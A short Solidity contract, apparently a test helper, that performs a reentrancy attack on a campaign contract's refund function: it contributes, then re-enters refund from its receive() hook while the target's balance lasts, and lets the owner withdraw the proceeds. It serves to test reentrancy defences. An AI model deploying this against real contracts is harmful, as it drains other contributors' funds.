// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

interface IRefundTarget {
    function contribute(uint256 id) external payable;

    function refund(uint256 id) external;
}

/// @title 
/// @notice
/// @dev 
contract ReentrancyAttacker {
    IRefundTarget public immutable target;
    uint256 public immutable campaignId;
    address public immutable owner;
    uint256 public deposited;
    uint256 public reentries;

    constructor(address target_, uint256 campaignId_) {
        target = IRefundTarget(target_);
        campaignId = campaignId_;
        owner = msg.sender;
    }

    /// @notice
    function fund() external payable {
        deposited += msg.value;
        target.contribute{value: msg.value}(campaignId);
    }

    /// @notice
    function attack() external {
        target.refund(campaignId);
    }

    receive() external payable {
        if (address(target).balance >= deposited) {
            ++reentries;
            target.refund(campaignId);
        }
    }

    /// @notice 
    function loot() external {
        require(msg.sender == owner, "owner only");
        (bool ok, ) = owner.call{value: address(this).balance}("");
        require(ok, "failed");
    }
}
